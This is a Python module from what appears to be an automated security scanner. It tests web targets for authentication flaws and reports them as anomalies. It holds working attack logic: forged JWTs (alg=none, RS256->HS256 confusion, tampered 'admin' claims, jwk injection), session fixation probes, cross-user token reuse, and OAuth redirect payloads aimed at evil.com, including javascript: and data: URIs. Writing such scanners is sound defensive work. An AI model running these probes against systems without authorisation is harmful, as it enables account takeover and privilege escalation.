"""
VEXT Brain - Authentication State Confusion Tester

Tests authentication edge cases including horizontal privilege escalation,
token reuse/confusion, JWT algorithm attacks, session fixation, and OAuth
flow manipulation.

Integration: Wired into tool_chains.py as AuthConfusionChain, runs after
authentication endpoints are discovered.

Feature flag: VEXT_AUTH_CONFUSION_ENABLED (default true)

Tested vuln types:
  - Horizontal privilege escalation (token reuse across users)
  - Expired / revoked token acceptance
  - Token confusion across API versions
  - Role escalation (user token on admin endpoints)
  - Session fixation
  - JWT algorithm attacks (none, RS256->HS256, expired, missing claims)
  - OAuth flow manipulation (redirect_uri, state bypass, scope escalation)
"""

from __future__ import annotations

import asyncio
import base64
import hashlib
import json
import logging
import os
import re
import secrets
import time
from dataclasses import dataclass, field
from typing import Any, Dict, List, Optional, Set, Tuple
from urllib.parse import parse_qs, urlencode, urljoin, urlparse

import httpx

logger = logging.getLogger(__name__)

AUTH_CONFUSION_ENABLED = os.getenv(
    "VEXT_AUTH_CONFUSION_ENABLED", "true"
).lower() in ("true", "1")

# Request timeout for individual probes (seconds)
_PROBE_TIMEOUT = int(os.getenv("AUTH_CONFUSION_TIMEOUT_S", "15"))

# Max concurrent requests
_MAX_CONCURRENCY = int(os.getenv("AUTH_CONFUSION_CONCURRENCY", "10"))


# ---------------------------------------------------------------------------
# Data structures
# ---------------------------------------------------------------------------

@dataclass
class BehaviorAnomaly:
    """A single authentication anomaly discovered during testing."""
    endpoint: str
    test_type: str       # token_reuse, expired_token, token_confusion, role_escalation,
                         # session_fixation, jwt_attack, oauth_flow
    expected: str
    actual: str
    severity: str        # info, low, medium, high, critical
    evidence: str


# ---------------------------------------------------------------------------
# JWT helpers
# ---------------------------------------------------------------------------

def _b64url_encode(data: bytes) -> str:
    """Base64url encode without padding."""
    return base64.urlsafe_b64encode(data).rstrip(b"=").decode("ascii")


def _b64url_decode(s: str) -> bytes:
    """Base64url decode with padding restoration."""
    s += "=" * (4 - len(s) % 4)
    return base64.urlsafe_b64decode(s)


def _parse_jwt(token: str) -> Optional[Tuple[Dict, Dict, str]]:
    """Parse a JWT into (header, payload, signature) or None on failure."""
    parts = token.split(".")
    if len(parts) != 3:
        return None
    try:
        header = json.loads(_b64url_decode(parts[0]))
        payload = json.loads(_b64url_decode(parts[1]))
        return header, payload, parts[2]
    except Exception:
        return None


def _forge_jwt(header: Dict, payload: Dict, signature: str = "") -> str:
    """Construct a JWT from parts. Uses empty signature by default (for none alg)."""
    h = _b64url_encode(json.dumps(header, separators=(",", ":")).encode())
    p = _b64url_encode(json.dumps(payload, separators=(",", ":")).encode())
    return f"{h}.{p}.{signature}"


# ---------------------------------------------------------------------------
# Main class
# ---------------------------------------------------------------------------

class AuthConfusionTester:
    """
    Tests authentication edge cases and state confusion vulnerabilities.
    All methods are async for parallelism.
    """

    def __init__(
        self,
        base_url: str,
        headers: Optional[Dict[str, str]] = None,
        cookies: Optional[Dict[str, str]] = None,
        scope_enforcer=None,
    ):
        self._base_url = base_url.rstrip("/")
        self._headers = headers or {}
        self._cookies = cookies or {}
        self._scope = scope_enforcer
        self._semaphore = asyncio.Semaphore(_MAX_CONCURRENCY)

    # ------------------------------------------------------------------
    # HTTP helper
    # ------------------------------------------------------------------

    async def _request(
        self,
        method: str,
        url: str,
        *,
        json_body: Any = None,
        extra_headers: Optional[Dict[str, str]] = None,
        extra_cookies: Optional[Dict[str, str]] = None,
        timeout: float = _PROBE_TIMEOUT,
    ) -> httpx.Response:
        """Fire a single probe request with concurrency limiting."""
        merged_headers = {**self._headers, **(extra_headers or {})}
        merged_cookies = {**self._cookies, **(extra_cookies or {})}
        async with self._semaphore:
            async with httpx.AsyncClient(
                headers=merged_headers,
                cookies=merged_cookies,
                timeout=timeout,
                follow_redirects=False,  # Important for OAuth redirect tests
                verify=False,
            ) as client:
                return await client.request(method, url, json=json_body)

    def _auth_header(self, token: str) -> Dict[str, str]:
        """Build an Authorization header from a token."""
        if token.startswith("Bearer ") or token.startswith("bearer "):
            return {"Authorization": token}
        return {"Authorization": f"Bearer {token}"}

    # ------------------------------------------------------------------
    # 1. Token reuse (horizontal privilege escalation)
    # ------------------------------------------------------------------

    async def test_token_reuse(
        self,
        endpoints: List[str],
        tokens: Dict[str, str],
    ) -> List[BehaviorAnomaly]:
        """
        Use token from user A on user B's endpoints to test for horizontal
        privilege escalation. tokens is a mapping of user_id -> token.
        """
        if not AUTH_CONFUSION_ENABLED:
            return []

        anomalies: List[BehaviorAnomaly] = []
        user_ids = list(tokens.keys())

        if len(user_ids) < 2:
            logger.debug("[auth_confusion] need at least 2 user tokens for reuse test")
            return anomalies

        tasks = []
        for endpoint in endpoints:
            for user_a in user_ids:
                for user_b in user_ids:
                    if user_a == user_b:
                        continue
                    tasks.append(
                        self._probe_token_reuse(endpoint, user_a, tokens[user_a], user_b)
                    )

        results = await asyncio.gather(*tasks, return_exceptions=True)
        for r in results:
            if isinstance(r, BehaviorAnomaly):
                anomalies.append(r)

        return anomalies

    async def _probe_token_reuse(
        self,
        endpoint: str,
        user_a: str,
        token_a: str,
        user_b: str,
    ) -> Optional[BehaviorAnomaly]:
        """Try user A's token on an endpoint that should belong to user B."""
        try:
            # Substitute user B's ID into the endpoint if it contains a user reference
            target_url = endpoint
            if "{user" in endpoint or user_b in endpoint:
                target_url = endpoint.replace(user_b, user_a) if user_b in endpoint else endpoint

            resp = await self._request(
                "GET", target_url,
                extra_headers=self._auth_header(token_a),
            )

            if resp.status_code < 400:
                resp_text = resp.text[:2048]
                # Check if we got user B's data with user A's token
                return BehaviorAnomaly(
                    endpoint=endpoint,
                    test_type="token_reuse",
                    expected=f"403/401 — user {user_a}'s token rejected for user {user_b}'s resource",
                    actual=f"HTTP {resp.status_code} — access granted with wrong user's token",
                    severity="critical",
                    evidence=f"GET {target_url} with user {user_a}'s token → "
                             f"status={resp.status_code}, body_snippet={resp_text[:512]}",
                )
        except Exception as exc:
            logger.debug("[auth_confusion] token reuse error: %s", exc)

        return None

    # ------------------------------------------------------------------
    # 2. Expired / revoked tokens
    # ------------------------------------------------------------------

    async def test_expired_tokens(
        self,
        endpoints: List[str],
        expired_tokens: Optional[List[str]] = None,
    ) -> List[BehaviorAnomaly]:
        """
        Use expired or revoked tokens to check if they still work.
        If no expired tokens provided, attempts to forge expired JWTs
        from any existing token in self._headers.
        """
        if not AUTH_CONFUSION_ENABLED:
            return []

        anomalies: List[BehaviorAnomaly] = []
        tokens_to_test: List[Tuple[str, str]] = []  # (description, token)

        if expired_tokens:
            for t in expired_tokens:
                tokens_to_test.append(("provided_expired", t))

        # Try to forge an expired JWT from the current auth header
        auth_header = self._headers.get("Authorization", "")
        if auth_header.startswith("Bearer "):
            current_token = auth_header[7:]
            parsed = _parse_jwt(current_token)
            if parsed:
                header, payload, sig = parsed
                # Forge token with exp in the past
                expired_payload = {**payload, "exp": 1000000000}  # 2001 — definitely expired
                tokens_to_test.append(("forged_expired", _forge_jwt(header, expired_payload, sig)))

                # Forge token with nbf in the future
                future_payload = {**payload, "nbf": 9999999999}
                tokens_to_test.append(("forged_not_before_future", _forge_jwt(header, future_payload, sig)))

        tasks = []
        for desc, token in tokens_to_test:
            for endpoint in endpoints:
                tasks.append(self._probe_expired_token(endpoint, token, desc))

        results = await asyncio.gather(*tasks, return_exceptions=True)
        for r in results:
            if isinstance(r, BehaviorAnomaly):
                anomalies.append(r)

        return anomalies

    async def _probe_expired_token(
        self,
        endpoint: str,
        token: str,
        description: str,
    ) -> Optional[BehaviorAnomaly]:
        """Test a single expired/revoked token on an endpoint."""
        try:
            resp = await self._request(
                "GET", endpoint,
                extra_headers=self._auth_header(token),
            )

            if resp.status_code < 400:
                return BehaviorAnomaly(
                    endpoint=endpoint,
                    test_type="expired_token",
                    expected=f"401 — {description} token should be rejected",
                    actual=f"HTTP {resp.status_code} — expired/invalid token accepted",
                    severity="high",
                    evidence=f"GET {endpoint} with {description} token → status={resp.status_code}. "
                             f"Token type: {description}",
                )
        except Exception as exc:
            logger.debug("[auth_confusion] expired token error: %s", exc)

        return None

    # ------------------------------------------------------------------
    # 3. Token confusion across API versions
    # ------------------------------------------------------------------

    async def test_token_confusion(
        self,
        endpoints: List[str],
        tokens: Optional[Dict[str, str]] = None,
    ) -> List[BehaviorAnomaly]:
        """
        Use tokens from one API version/endpoint on another to test
        whether token scoping is properly enforced.
        """
        if not AUTH_CONFUSION_ENABLED:
            return []

        anomalies: List[BehaviorAnomaly] = []

        # Generate version-swapped URLs
        version_patterns = [
            (r"/v1/", "/v2/"), (r"/v2/", "/v1/"),
            (r"/v1/", "/v3/"), (r"/v3/", "/v1/"),
            (r"/api/v1/", "/api/v2/"), (r"/api/v2/", "/api/v1/"),
            (r"/api/", "/internal/"), (r"/internal/", "/api/"),
            (r"/public/", "/admin/"), (r"/admin/", "/public/"),
        ]

        tasks = []
        token_to_use = None

        if tokens:
            token_to_use = list(tokens.values())[0]
        elif "Authorization" in self._headers:
            auth = self._headers["Authorization"]
            token_to_use = auth[7:] if auth.startswith("Bearer ") else auth

        if not token_to_use:
            return anomalies

        for endpoint in endpoints:
            for pattern, replacement in version_patterns:
                swapped = re.sub(pattern, replacement, endpoint)
                if swapped != endpoint:
                    tasks.append(
                        self._probe_token_confusion(endpoint, swapped, token_to_use, pattern)
                    )

        results = await asyncio.gather(*tasks, return_exceptions=True)
        for r in results:
            if isinstance(r, BehaviorAnomaly):
                anomalies.append(r)

        return anomalies

    async def _probe_token_confusion(
        self,
        original_endpoint: str,
        swapped_endpoint: str,
        token: str,
        swap_desc: str,
    ) -> Optional[BehaviorAnomaly]:
        """Try a token from one API version on another version's endpoint."""
        try:
            resp = await self._request(
                "GET", swapped_endpoint,
                extra_headers=self._auth_header(token),
            )

            if resp.status_code < 400:
                return BehaviorAnomaly(
                    endpoint=swapped_endpoint,
                    test_type="token_confusion",
                    expected=f"401/403 — token scoped to {original_endpoint} rejected on {swapped_endpoint}",
                    actual=f"HTTP {resp.status_code} — token accepted on different API version",
                    severity="high",
                    evidence=f"Token from {original_endpoint} accepted at {swapped_endpoint} "
                             f"(swap: {swap_desc}) → status={resp.status_code}",
                )
        except Exception as exc:
            logger.debug("[auth_confusion] token confusion error: %s", exc)

        return None

    # ------------------------------------------------------------------
    # 4. Role escalation
    # ------------------------------------------------------------------

    async def test_role_escalation(
        self,
        endpoints: List[str],
        user_token: str,
        admin_endpoints: List[str],
    ) -> List[BehaviorAnomaly]:
        """
        Try accessing admin endpoints with a regular user token.
        Tests vertical privilege escalation.
        """
        if not AUTH_CONFUSION_ENABLED:
            return []

        anomalies: List[BehaviorAnomaly] = []
        tasks = []

        for endpoint in admin_endpoints:
            for method in ("GET", "POST", "PUT", "DELETE"):
                tasks.append(self._probe_role_escalation(endpoint, user_token, method))

        results = await asyncio.gather(*tasks, return_exceptions=True)
        for r in results:
            if isinstance(r, BehaviorAnomaly):
                anomalies.append(r)

        return anomalies

    async def _probe_role_escalation(
        self,
        endpoint: str,
        user_token: str,
        method: str,
    ) -> Optional[BehaviorAnomaly]:
        """Try accessing an admin endpoint with a user-level token."""
        try:
            resp = await self._request(
                method, endpoint,
                extra_headers=self._auth_header(user_token),
                json_body={} if method in ("POST", "PUT") else None,
            )

            if resp.status_code < 400:
                resp_text = resp.text[:2048]
                return BehaviorAnomaly(
                    endpoint=endpoint,
                    test_type="role_escalation",
                    expected=f"403 — regular user token rejected on admin endpoint",
                    actual=f"HTTP {resp.status_code} — {method} succeeded with user token",
                    severity="critical",
                    evidence=f"{method} {endpoint} with user token → status={resp.status_code}, "
                             f"body_snippet={resp_text[:512]}",
                )
        except Exception as exc:
            logger.debug("[auth_confusion] role escalation error: %s", exc)

        return None

    # ------------------------------------------------------------------
    # 5. Session fixation
    # ------------------------------------------------------------------

    async def test_session_fixation(
        self,
        auth_endpoint: str,
    ) -> List[BehaviorAnomaly]:
        """
        Test if the session ID can be set by an attacker before the victim
        authenticates. Checks whether the server accepts and retains
        a pre-set session cookie.
        """
        if not AUTH_CONFUSION_ENABLED:
            return []

        anomalies: List[BehaviorAnomaly] = []

        # Common session cookie names
        session_names = [
            "JSESSIONID", "PHPSESSID", "session_id", "sessionid",
            "sid", "connect.sid", "ASP.NET_SessionId", "session",
        ]

        for cookie_name in session_names:
            attacker_sid = secrets.token_hex(16)

            try:
                # Step 1: Send a request with an attacker-chosen session ID
                resp1 = await self._request(
                    "GET", auth_endpoint,
                    extra_cookies={cookie_name: attacker_sid},
                )

                # Step 2: Check if the server accepted and echoed back our session
                set_cookie_header = resp1.headers.get("set-cookie", "")

                # If server did NOT rotate the session and kept our value
                if attacker_sid in set_cookie_header or resp1.status_code < 400:
                    # Step 3: Verify the session is still usable
                    resp2 = await self._request(
                        "GET", auth_endpoint,
                        extra_cookies={cookie_name: attacker_sid},
                    )

                    if resp2.status_code < 400 and attacker_sid in resp2.headers.get("set-cookie", ""):
                        anomalies.append(BehaviorAnomaly(
                            endpoint=auth_endpoint,
                            test_type="session_fixation",
                            expected="Server should rotate session ID after authentication",
                            actual=f"Server accepted pre-set {cookie_name}={attacker_sid[:8]}... "
                                   f"and did not rotate",
                            severity="high",
                            evidence=f"Pre-set {cookie_name} cookie retained across requests. "
                                     f"Set-Cookie header: {set_cookie_header[:256]}",
                        ))
            except Exception as exc:
                logger.debug("[auth_confusion] session fixation error: %s", exc)

        return anomalies

    # ------------------------------------------------------------------
    # 6. JWT attacks
    # ------------------------------------------------------------------

    async def test_jwt_attacks(
        self,
        token: str,
        endpoints: Optional[List[str]] = None,
    ) -> List[BehaviorAnomaly]:
        """
        Test JWT-specific attacks: none algorithm, key confusion (RS256->HS256),
        expired but not checked, missing required claims.
        """
        if not AUTH_CONFUSION_ENABLED:
            return []

        anomalies: List[BehaviorAnomaly] = []
        parsed = _parse_jwt(token)
        if not parsed:
            logger.debug("[auth_confusion] failed to parse JWT")
            return anomalies

        header, payload, original_sig = parsed
        test_endpoints = endpoints or [self._base_url]

        # Generate attack tokens
        attack_tokens: List[Tuple[str, str, str]] = []

        # Attack 1: "none" algorithm
        none_header = {**header, "alg": "none"}
        attack_tokens.append((
            "alg_none",
            _forge_jwt(none_header, payload, ""),
            "JWT with alg=none (unsigned)",
        ))

        # Also try None, NONE, nOnE variants
        for alg_variant in ["None", "NONE", "nOnE"]:
            variant_header = {**header, "alg": alg_variant}
            attack_tokens.append((
                f"alg_{alg_variant}",
                _forge_jwt(variant_header, payload, ""),
                f"JWT with alg={alg_variant}",
            ))

        # Attack 2: RS256 -> HS256 key confusion
        if header.get("alg", "").upper().startswith("RS"):
            hs256_header = {**header, "alg": "HS256"}
            # Sign with an empty key (would need the public key for real attack)
            attack_tokens.append((
                "rs256_to_hs256",
                _forge_jwt(hs256_header, payload, _b64url_encode(b"\x00" * 32)),
                "JWT algorithm confusion RS256->HS256",
            ))

        # Attack 3: Expired token (exp in the past but keep original sig)
        expired_payload = {**payload, "exp": 1000000000}
        attack_tokens.append((
            "expired_kept_sig",
            _forge_jwt(header, expired_payload, original_sig),
            "JWT with expired timestamp but original signature",
        ))

        # Attack 4: Missing claims
        for claim_to_remove in ("sub", "iss", "aud", "exp", "iat"):
            if claim_to_remove in payload:
                stripped_payload = {k: v for k, v in payload.items() if k != claim_to_remove}
                attack_tokens.append((
                    f"missing_{claim_to_remove}",
                    _forge_jwt(header, stripped_payload, original_sig),
                    f"JWT with {claim_to_remove} claim removed",
                ))

        # Attack 5: Modified sub/role
        if "sub" in payload:
            tampered_payload = {**payload, "sub": "admin"}
            attack_tokens.append((
                "tampered_sub_admin",
                _forge_jwt(header, tampered_payload, original_sig),
                "JWT with sub changed to 'admin'",
            ))

        if "role" in payload:
            tampered_payload = {**payload, "role": "admin"}
            attack_tokens.append((
                "tampered_role_admin",
                _forge_jwt(header, tampered_payload, original_sig),
                "JWT with role changed to 'admin'",
            ))

        # Attack 6: Empty signature
        attack_tokens.append((
            "empty_signature",
            _forge_jwt(header, payload, ""),
            "JWT with empty signature",
        ))

        # Attack 7: jwk injection header
        jwk_header = {
            **header,
            "jwk": {
                "kty": "RSA",
                "n": _b64url_encode(b"\x00" * 256),
                "e": _b64url_encode(b"\x01\x00\x01"),
            },
        }
        attack_tokens.append((
            "jwk_injection",
            _forge_jwt(jwk_header, payload, _b64url_encode(b"\x00" * 32)),
            "JWT with injected JWK in header",
        ))

        # Test each attack token against each endpoint
        tasks = []
        for attack_name, attack_token, description in attack_tokens:
            for ep in test_endpoints:
                tasks.append(
                    self._probe_jwt_attack(ep, attack_token, attack_name, description)
                )

        results = await asyncio.gather(*tasks, return_exceptions=True)
        for r in results:
            if isinstance(r, BehaviorAnomaly):
                anomalies.append(r)

        return anomalies

    async def _probe_jwt_attack(
        self,
        endpoint: str,
        token: str,
        attack_name: str,
        description: str,
    ) -> Optional[BehaviorAnomaly]:
        """Test a single JWT attack token against an endpoint."""
        try:
            resp = await self._request(
                "GET", endpoint,
                extra_headers=self._auth_header(token),
            )

            if resp.status_code < 400:
                severity = "critical"
                if attack_name.startswith("missing_"):
                    severity = "high"
                elif attack_name.startswith("expired"):
                    severity = "high"

                return BehaviorAnomaly(
                    endpoint=endpoint,
                    test_type="jwt_attack",
                    expected=f"401 — {description} should be rejected",
                    actual=f"HTTP {resp.status_code} — tampered JWT accepted",
                    severity=severity,
                    evidence=f"GET {endpoint} with {description} → status={resp.status_code}. "
                             f"Attack: {attack_name}",
                )
        except Exception as exc:
            logger.debug("[auth_confusion] JWT attack error: %s", exc)

        return None

    # ------------------------------------------------------------------
    # 7. OAuth flow manipulation
    # ------------------------------------------------------------------

    async def test_oauth_flows(
        self,
        auth_url: str,
    ) -> List[BehaviorAnomaly]:
        """
        Test OAuth flow vulnerabilities: redirect_uri manipulation,
        state parameter bypass, and scope escalation.
        """
        if not AUTH_CONFUSION_ENABLED:
            return []

        anomalies: List[BehaviorAnomaly] = []
        parsed = urlparse(auth_url)
        base_params = parse_qs(parsed.query)

        # Extract original redirect_uri if present
        original_redirect = base_params.get("redirect_uri", [""])[0]
        original_state = base_params.get("state", [""])[0]
        original_scope = base_params.get("scope", [""])[0]
        client_id = base_params.get("client_id", [""])[0]

        # --- Test 1: redirect_uri manipulation ---
        malicious_redirects = []
        if original_redirect:
            redirect_parsed = urlparse(original_redirect)
            base_domain = redirect_parsed.netloc

            malicious_redirects = [
                # Open redirect via subdomain
                original_redirect.replace(base_domain, f"evil.{base_domain}"),
                # Path traversal
                original_redirect + "/../../../evil",
                # Fragment injection
                original_redirect + "#@evil.com",
                # Parameter injection
                original_redirect + "?next=https://evil.com",
                # Completely different domain
                "https://evil.com/callback",
                # Data URI
                "data:text/html,<script>alert(1)</script>",
                # JavaScript URI
                "javascript:alert(1)",
                # Null byte
                original_redirect + "%00.evil.com",
                # URL encoding tricks
                original_redirect.replace("://", "://%40evil.com@"),
            ]

        for evil_redirect in malicious_redirects:
            try:
                # Build the auth URL with manipulated redirect_uri
                test_params = {**{k: v[0] for k, v in base_params.items()}}
                test_params["redirect_uri"] = evil_redirect
                test_url = f"{parsed.scheme}://{parsed.netloc}{parsed.path}?{urlencode(test_params)}"

                resp = await self._request("GET", test_url)

                # If server redirects to our evil URL, that is a vulnerability
                location = resp.headers.get("location", "")
                if resp.status_code in (301, 302, 303, 307, 308):
                    if "evil" in location.lower() or location.startswith(evil_redirect[:20]):
                        anomalies.append(BehaviorAnomaly(
                            endpoint=auth_url,
                            test_type="oauth_flow",
                            expected="Reject manipulated redirect_uri",
                            actual=f"Server redirected to {location[:128]}",
                            severity="critical",
                            evidence=f"OAuth redirect_uri manipulation: set to {evil_redirect[:128]} "
                                     f"→ server redirected to {location[:256]}",
                        ))
                elif resp.status_code < 400 and evil_redirect in resp.text:
                    anomalies.append(BehaviorAnomaly(
                        endpoint=auth_url,
                        test_type="oauth_flow",
                        expected="Reject manipulated redirect_uri",
                        actual=f"HTTP {resp.status_code} — evil redirect_uri accepted in page",
                        severity="high",
                        evidence=f"redirect_uri={evil_redirect[:128]} reflected in response body",
                    ))
            except Exception as exc:
                logger.debug("[auth_confusion] OAuth redirect test error: %s", exc)

        # --- Test 2: state parameter bypass ---
        state_tests = [
            ("missing_state", {k: v[0] for k, v in base_params.items() if k != "state"}),
            ("empty_state", {**{k: v[0] for k, v in base_params.items()}, "state": ""}),
            ("predictable_state", {**{k: v[0] for k, v in base_params.items()}, "state": "1234"}),
        ]

        for test_name, test_params in state_tests:
            try:
                test_url = f"{parsed.scheme}://{parsed.netloc}{parsed.path}?{urlencode(test_params)}"
                resp = await self._request("GET", test_url)

                if resp.status_code < 400 or resp.status_code in (301, 302, 303, 307, 308):
                    location = resp.headers.get("location", "")
                    if resp.status_code in (301, 302, 303, 307, 308) or resp.status_code == 200:
                        anomalies.append(BehaviorAnomaly(
                            endpoint=auth_url,
                            test_type="oauth_flow",
                            expected=f"Reject request with {test_name}",
                            actual=f"HTTP {resp.status_code} — OAuth flow continued without valid state",
                            severity="high" if test_name == "missing_state" else "medium",
                            evidence=f"OAuth {test_name}: request accepted → status={resp.status_code}, "
                                     f"location={location[:256]}",
                        ))
            except Exception as exc:
                logger.debug("[auth_confusion] OAuth state test error: %s", exc)

        # --- Test 3: scope escalation ---
        if original_scope:
            escalated_scopes = [
                original_scope + " admin",
                original_scope + " write",
                original_scope + " user:admin",
                "openid profile email admin",
                "*",
                "admin read write delete",
            ]

            for evil_scope in escalated_scopes:
                try:
                    test_params = {**{k: v[0] for k, v in base_params.items()}}
                    test_params["scope"] = evil_scope
                    test_url = f"{parsed.scheme}://{parsed.netloc}{parsed.path}?{urlencode(test_params)}"
                    resp = await self._request("GET", test_url)

                    if resp.status_code < 400 or resp.status_code in (301, 302, 303, 307, 308):
                        # Check if the escalated scope was accepted
                        location = resp.headers.get("location", "")
                        if "scope" in location and "admin" in location.lower():
                            anomalies.append(BehaviorAnomaly(
                                endpoint=auth_url,
                                test_type="oauth_flow",
                                expected=f"Reject escalated scope: {evil_scope}",
                                actual=f"HTTP {resp.status_code} — escalated scope accepted",
                                severity="critical",
                                evidence=f"OAuth scope escalation: {evil_scope} accepted "
                                         f"→ location={location[:256]}",
                            ))
                except Exception as exc:
                    logger.debug("[auth_confusion] OAuth scope test error: %s", exc)

        return anomalies
